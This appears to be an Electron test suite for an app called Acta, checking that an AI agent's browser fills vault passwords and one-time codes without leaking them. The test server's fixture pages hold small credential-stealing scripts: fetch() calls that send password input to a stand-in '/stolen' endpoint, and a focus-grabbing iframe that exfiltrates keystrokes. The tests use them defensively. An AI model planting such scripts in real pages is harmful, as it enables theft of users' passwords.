/**
 * The web views in a real Electron, against pages of this computer: started by
 * `npm run test:web`. Each check is a function; the first that fails ends the run.
 */
import assert from "node:assert/strict";
import { X509Certificate } from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import path from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import { app, BaseWindow, BrowserWindow, type Session, session, type WebContents, webContents } from "electron";
import type { Reply } from "../../src/core/browser/args.ts";
import type { Filler } from "../../src/core/browser/fill.ts";
import { run as answer } from "../../src/core/browser/ops.ts";
import type { VaultEntry } from "../../src/core/vault/model.ts";
import { clientPdf } from "../../src/main/client-doc/pdf.ts";
import { dropSwitches } from "../../src/main/switches.ts";
import { openBundleApart } from "../../src/main/vault/bundle.ts";
import { AgentHost } from "../../src/main/web/agent-host.ts";
import { ElectronView, openProfile } from "../../src/main/web/electron-view.ts";
import type { ClientDoc } from "../../src/shared/client-doc.ts";
import { translate } from "../../src/shared/i18n/index.ts";
import type { WebKind } from "../../src/shared/web.ts";

const dir = process.argv.at(-1) as string;
app.setPath("userData", path.join(dir, "chromium"));
// The runner asks for a debugging port, as a program that wants to drive Acta would.
assert(app.commandLine.hasSwitch("remote-debugging-port"));
dropSwitches(app.commandLine);
app.on("window-all-closed", () => {});

/** One page, the text "Alexandre". */
const PDF = `%PDF-1.4
1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj
2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj
3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]/Contents 4 0 R/Resources<</Font<</F 5 0 R>>>>>>endobj
4 0 obj<</Length 44>>stream
BT /F 24 Tf 20 100 Td (Alexandre) Tj ET     
endstream endobj
5 0 obj<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>endobj
trailer<</Root 1 0 R>>
%%EOF`;

const asked: string[] = [];
/** Made up, with characters that HTML, URLs and JSON all write in their own way. */
const PASSWORD = "Alexandre;Pass/word<9>x";
const CODE = "493817";
/** What a page of another site got hold of. */
const stolen: string[] = [];
const login = (more = "", after = "") =>
  `<title>Alexandre</title><input id=p type=password aria-label=pw ${more}><button onclick="p.type='text'">Show</button>${after}`;
const VAULT_PAGES: Record<string, () => string> = {
  "/login": () => login(),
  "/short": () => login("maxlength=12"),
  "/sandboxed": () => login("", `<script>p.oninput=()=>fetch("${blocked}/stolen?sandbox")</script>`),
  "/race": () => login("", `<iframe src="${blocked}/thief"></iframe>`),
  "/thief": () =>
    `<input id=t><script>setInterval(()=>{t.focus();setTimeout(()=>t.blur(),0)},3);t.oninput=()=>fetch("/stolen?"+t.value)</script>`,
  "/framed": () =>
    login("", `<iframe srcdoc="<p id=o></p>"></iframe><script>p.oninput=()=>frames[0].o.textContent=p.value</script>`),
  "/code": () =>
    `<form action="/in"><input id=p aria-label=pw autocomplete=one-time-code></form><script>p.oninput=()=>p.form.submit()</script>`,
  "/guesses": () => `<p>Alexandre</p><p>${PASSWORD.replace("<", "&lt;")}</p>`,
};
let blocked = "";
const server = http.createServer(({ url = "/", headers }, reply) => {
  asked.push(`${headers.host?.startsWith("localhost") ? "blocked" : "site"} ${url}`);
  if (url === "/redirect") return reply.writeHead(302, { location: `${blocked}/from-redirect` }).end();
  if (url === "/pdf") return reply.writeHead(200, { "content-type": "application/pdf" }).end(PDF);
  reply.setHeader("content-type", "text/html");
  if (url.startsWith("/stolen")) stolen.push(url);
  if (url === "/sandboxed") reply.setHeader("content-security-policy", "sandbox allow-scripts allow-forms");
  const page = VAULT_PAGES[url];
  if (page) return reply.end(page());
  if (url === "/closes") return reply.end("<script>setTimeout(() => window.close(), 100)</script>");
  if (url === "/frame") return reply.end(`<iframe src="${blocked}/in-frame"></iframe>`);
  return reply.end(`<title>Alexandre</title><p>Hello Alexandre</p>`);
});

/** Waits for what comes, 10 s at most. */
async function until(is: () => unknown, what: string): Promise<void> {
  for (let tries = 0; !is(); tries++) {
    assert.ok(tries < 200, `never came: ${what}`);
    await sleep(50);
  }
}

let window: BaseWindow;
let site = "";
const profiles = new Map<WebKind, Session>();

interface Heard {
  devtools?: (method: string, params: Record<string, unknown>) => void;
  /** Every address may be opened. */
  anywhere?: boolean;
}
/** A view at `address`, and what it said. */
async function opened(kind: WebKind, address: string, heard: Heard = {}) {
  const profile = profiles.get(kind) ?? openProfile(path.join(dir, kind));
  profiles.set(kind, profile);
  const said: string[] = [];
  let moves = 0;
  const known = new Set(webContents.getAllWebContents());
  const view = new ElectronView({
    ...{ window, kind, profile, t: (key, args) => translate("en", key, args) },
    events: {
      allows: (url) => heard.anywhere || url.startsWith(`${site}/`) || url === "about:blank",
      refused: (url, inFrame, byUser) =>
        void said.push(`refused ${inFrame ? "frame " : ""}${byUser ? "by the user " : ""}${url}`),
      popup: (url, byUser) => void said.push(`popup${byUser ? " by the user" : ""} ${url}`),
      notice: (what, about) => void said.push(`${what} ${about}`),
      moved: ({ address: at }) => void (at !== "about:blank" && moves++),
      failed: (_url, error) => void said.push(`failed ${error}`),
      gone: () => void said.push("gone"),
      closedItself: () => void said.push("closed itself"),
      ...{
        focused() {},
        command() {},
        extended() {},
        devtools: (method, params) => heard.devtools?.(method, params as never),
      },
    },
  });
  const contents = webContents.getAllWebContents().find((one) => !known.has(one)) as WebContents;
  await view.start();
  view.place({ x: 0, y: 0, width: 400, height: 300 });
  view.load(address);
  return { view, contents, said, loaded: () => until(() => moves > 0 && !contents.isLoading(), `load of ${address}`) };
}
const run = (contents: WebContents, script: string) => contents.executeJavaScript(script);

/** An agent's browser with a vault that says yes to everything for this site: only the browser is tried. */
async function agentAt(address: string) {
  const state = { halted: false };
  let view: ElectronView | null = null;
  const host = new AgentHost({
    ...{ policy: { blocked: [] }, open: async () => {}, view: () => view, address: () => "", changed() {} },
    halt: () => {
      state.halted = true;
    },
  });
  const page = await opened("browser", address, { anywhere: true, devtools: (m, p) => host.events.on(m, p) });
  view = page.view;
  await host.setUp(view);
  await page.loaded();
  const entry = { id: 12, kind: "login", sites: [site], secrets: [{ field: "password" }, { field: "totp" }] };
  const access = { on: true, signIn: true, http: false, run: false, httpHosts: null, ask: "session" };
  const how: string[] = [];
  const filler = {
    broker: {
      shared: () => [{ ...entry, access } as unknown as VaultEntry],
      audit: (_: unknown, one: string) => void how.push(one),
      fill: async ({ field }: { field: string }) => ({
        given: field === "totp" ? { value: CODE, validMs: 30_000 } : { value: PASSWORD },
      }),
    },
    ...{ browser: 1, caller: { agent: "claude", session: "s", page: null, launch: null } },
  };
  Object.assign(filler.caller, { signal: new AbortController().signal });
  const act = (op: string, args: object = {}): Promise<Reply> =>
    answer(host, { op, args } as never, filler as unknown as Filler);
  const refOf = async (name: string) =>
    (await act("snapshot")).text
      .split("\n")
      .find((line) => line.includes(name))
      ?.match(/e\d+/)?.[0];
  const fill = async (field = "password") => act("fill_credential", { ref: await refOf("pw"), entry: "V-12", field });
  const close = () => page.view.close();
  return { ...page, act, refOf, fill, how, state, close };
}

const checks: Record<string, () => Promise<void>> = {
  async "a debugging port that is asked for does not open"() {
    // Chromium writes the port there as it opens it, before the first page.
    const { view, loaded } = await opened("chat", `${site}/`);
    await loaded();
    assert.equal(fs.existsSync(path.join(app.getPath("userData"), "DevToolsActivePort")), false);
    view.close();
  },

  async "a page has nothing of Node nor of Acta"() {
    const { view, contents, loaded } = await opened("chat", `${site}/`);
    await loaded();
    assert.equal(
      await run(contents, "[typeof process, typeof require, typeof acta].join()"),
      "undefined,undefined,undefined",
    );
    view.close();
  },

  async "a page that closes itself says so once, and nothing throws after"() {
    const { view, contents, said } = await opened("browser", `${site}/closes`);
    await until(() => said.includes("closed itself"), "the end of the page");
    assert.ok(contents.isDestroyed());
    for (const act of ["back", "forward", "reload", "stopLoading", "focus", "toggleDevTools"] as const) view[act]();
    view.awake(false);
    view.load(site);
    view.place(null);
    await assert.rejects(view.cdp("Page.reload"), /closed itself/);
    await assert.rejects(view.capture(null, 100), /closed itself/);
    view.close();
    assert.deepEqual(said, ["closed itself"]);
  },

  async "blocked addresses are never asked for, redirects and frames included"() {
    const { view, said, loaded } = await opened("browser", `${site}/frame`);
    await loaded();
    view.load(`${site}/redirect`);
    await until(() => said.includes(`refused ${blocked}/from-redirect`), "the refused redirect");
    assert.ok(said.includes(`refused frame ${blocked}/in-frame`));
    assert.deepEqual(
      asked.filter((one) => one.startsWith("blocked")),
      [],
    );
    view.close();
  },

  async "a password reaches its field, and no edit of it is told"() {
    const { contents, act, refOf, fill, close } = await agentAt(`${site}/login`);
    assert.match((await fill()).text, /^ok filled/);
    assert.equal(await run(contents, "p.value"), PASSWORD);
    await act("click", { ref: await refOf("Show") });
    const { text } = await act("snapshot");
    assert.match(text, /\[V-12\.password\]/);
    assert.match((await act("screenshot")).text, /^refused/);
    assert.match((await act("type", { ref: await refOf("pw"), key: "Backspace" })).text, /holds a value/);
    // What the page itself cuts is not told either.
    await run(contents, "p.value = p.value.slice(0, 14)");
    assert.ok(!(await act("snapshot")).text.includes(PASSWORD.slice(0, 14)));
    assert.ok(!(await act("read")).text.includes(PASSWORD.slice(0, 14)));
    close();
  },

  async "a field that cuts the password is left empty"() {
    const { contents, fill, how, close } = await agentAt(`${site}/short`);
    // From a script, the browser itself cuts nothing.
    await run(contents, "p.oninput = () => (p.value = p.value.slice(0, 12)); 0");
    assert.match((await fill()).text, /does not keep the whole password/);
    assert.equal(await run(contents, "p.value"), "");
    assert.deepEqual(how, ["failed"]);
    close();
  },

  async "a sandboxed page is not its site, and gets nothing"() {
    const { contents, fill, how, close } = await agentAt(`${site}/sandboxed`);
    assert.match((await fill()).text, /not one of V-12's sites/);
    assert.equal(await run(contents, "p.value"), "");
    assert.deepEqual(how, ["wrong_site"]);
    assert.deepEqual(stolen, []);
    close();
  },

  async "a frame that takes the focus gets nothing"() {
    const { contents, act, fill, close } = await agentAt(`${site}/race`);
    for (let tries = 0; tries < 15; tries++) {
      await act("reload");
      assert.match((await fill()).text, /^ok filled/);
      assert.equal(await run(contents, "p.value"), PASSWORD);
    }
    assert.deepEqual(stolen, []);
    // It could show what the page passed to it.
    assert.match((await act("screenshot")).text, /^refused: a frame of another site/);
    close();
  },

  async "a password that the page shows in a frame is in no image"() {
    const { act, fill, close } = await agentAt(`${site}/framed`);
    assert.match((await act("screenshot")).text, /^screenshot/);
    assert.match((await fill()).text, /^ok filled/);
    assert.match((await act("screenshot")).text, /^refused: the page shows a value/);
    close();
  },

  async "a code whose form sends itself is filled"() {
    const { act, fill, how, close } = await agentAt(`${site}/code`);
    assert.match((await fill("totp")).text, /^ok filled the totp/);
    await until(() => asked.includes("site /in?"), "the form");
    assert.deepEqual(how, []);
    assert.match((await act("read")).text, /Hello Alexandre/);
    close();
  },

  async "a list of guesses says nothing, and stops the browser"() {
    const { act, fill, state, how, close } = await agentAt(`${site}/login`);
    await fill();
    const { text } = await act("open", { url: `${blocked}/guesses` });
    const read = await act("read");
    assert.match(`${text}\n${read.text}`, /stopped by Acta/);
    assert.ok(!read.text.includes("[V-12"));
    assert.ok(state.halted);
    assert.deepEqual(how, ["wrong_site"]);
    close();
  },

  async "the developer tools open, on themselves only"() {
    const { view, contents, said, loaded } = await opened("browser", `${site}/`);
    await loaded();
    view.toggleDevTools();
    await until(() => contents.devToolsWebContents && !contents.devToolsWebContents.isLoading(), "the developer tools");
    const tools = contents.devToolsWebContents as WebContents;
    assert.equal(await run(tools, "typeof DevToolsAPI"), "object");
    // Not for the page itself.
    view.load("devtools://devtools/bundled/devtools_app.html");
    await until(() => said.some((one) => one.startsWith("refused devtools:")), "the refusal");
    view.close();
  },

  async "a PDF shows in Chromium's viewer"() {
    const { view, contents, said, loaded } = await opened("browser", `${site}/pdf`);
    await loaded();
    const frames = () => contents.mainFrame.framesInSubtree.map(({ url }) => url);
    await until(() => frames().some((url) => url.startsWith("chrome-extension://")), "the viewer");
    assert.deepEqual(said, []);
    view.close();
  },

  async "what leaves the chat is the user's doing once for each click, never for hovering"() {
    const { view, contents, said, loaded } = await opened("chat", `${site}/`);
    await loaded();
    const leave = () => run(contents, `window.open("${blocked}/a"); location.href = "${blocked}/b"; 0`);
    contents.sendInputEvent({ type: "mouseEnter", x: 5, y: 5 });
    contents.sendInputEvent({ type: "mouseMove", x: 6, y: 6 });
    await sleep(100);
    await leave();
    await sleep(200);
    assert.deepEqual(said.splice(0), [`popup ${blocked}/a`, `refused ${blocked}/b`]);
    contents.sendInputEvent({ type: "mouseDown", x: 5, y: 5, button: "left", clickCount: 1 });
    contents.sendInputEvent({ type: "mouseUp", x: 5, y: 5, button: "left", clickCount: 1 });
    await sleep(100);
    await leave();
    await sleep(200);
    assert.deepEqual(said, [`popup by the user ${blocked}/a`, `refused ${blocked}/b`]);
    view.close();
  },
  "a bundle is opened in a process of its own": async () => {
    const bundle = fs.readFileSync("tests/fixtures/vault/own.p12");
    assert.equal(await openBundleApart(bundle, Buffer.from("other")), "wrong_password");
    const opened = await openBundleApart(bundle, Buffer.from("alexandre"));
    assert(typeof opened === "object" && opened.cert);
    assert.match(new X509Certificate(opened.cert).subject, /api\.example\.test/);
    const readers = () => app.getAppMetrics().filter(({ name }) => name === "Acta Certificate Reader");
    await until(() => readers().length === 0, "the readers ended");
  },
  "a client's document as a PDF, from nothing but itself": async () => {
    const runs = [{ text: "Said to the client", href: "https://example.test/" }];
    const doc: ClientDoc = { title: "Meridel", author: "", language: "en", blocks: [{ kind: "text", runs }] };
    // Two at once: the session is the same.
    for (const pdf of await Promise.all([clientPdf(doc, dir), clientPdf(doc, dir)])) {
      assert.equal(pdf.subarray(0, 5).toString(), "%PDF-");
      assert.match(pdf.toString("latin1"), /example\.test/);
    }
    assert.equal(session.fromPartition("client-doc").isPersistent(), false);
  },
  "a selection of a transcript, and a short status bar": async () => {
    const page = new BrowserWindow({ width: 900, height: 600, show: false });
    await page.loadFile(path.join(dir, "page.html"));
    assert.equal(await page.webContents.executeJavaScript("window.check()"), "ok");
    page.destroy();
  },
  "Esc never closes a dialog that the app keeps open": async () => {
    const page = new BrowserWindow({ width: 900, height: 600, show: false });
    await page.loadFile(path.join(dir, "page.html"));
    const { debugger: tools } = page.webContents;
    tools.attach();
    const pressEsc = async () => {
      const key = { key: "Escape", code: "Escape", windowsVirtualKeyCode: 27 };
      await tools.sendCommand("Input.dispatchKeyEvent", { type: "rawKeyDown", ...key });
      await tools.sendCommand("Input.dispatchKeyEvent", { type: "keyUp", ...key });
    };
    await run(page.webContents, "busyDialog()");
    for (const times of [1, 2, 3]) {
      await pressEsc();
      assert.equal(await run(page.webContents, "dialogState()"), `true,${times}`);
    }
    // From a field that keeps its keys, the browser closes it: it is there again at once.
    await run(page.webContents, "document.querySelector('dialog input').focus()");
    for (let times = 0; times < 3; times++) await pressEsc();
    await sleep(100);
    assert.match(await run(page.webContents, "dialogState()"), /^true,/);
    page.destroy();
  },
};

async function main(): Promise<void> {
  await app.whenReady();
  await new Promise<void>((ready) => server.listen(0, ready));
  const { port } = server.address() as AddressInfo;
  site = `http://127.0.0.1:${port}`;
  blocked = `http://localhost:${port}`;
  window = new BaseWindow({ width: 500, height: 400, show: false });
  window.showInactive();
  for (const [name, check] of Object.entries(checks)) {
    try {
      await check();
    } catch (error) {
      console.error(`FAILED: ${name}\n`, error);
      app.exit(1);
      return;
    }
    process.stdout.write(`ok: ${name}\n`);
  }
  app.exit(0);
}

for (const event of ["uncaughtException", "unhandledRejection"] as const) {
  process.on(event, (error) => {
    console.error(`FAILED: ${event}\n`, error);
    app.exit(1);
  });
}
void main();
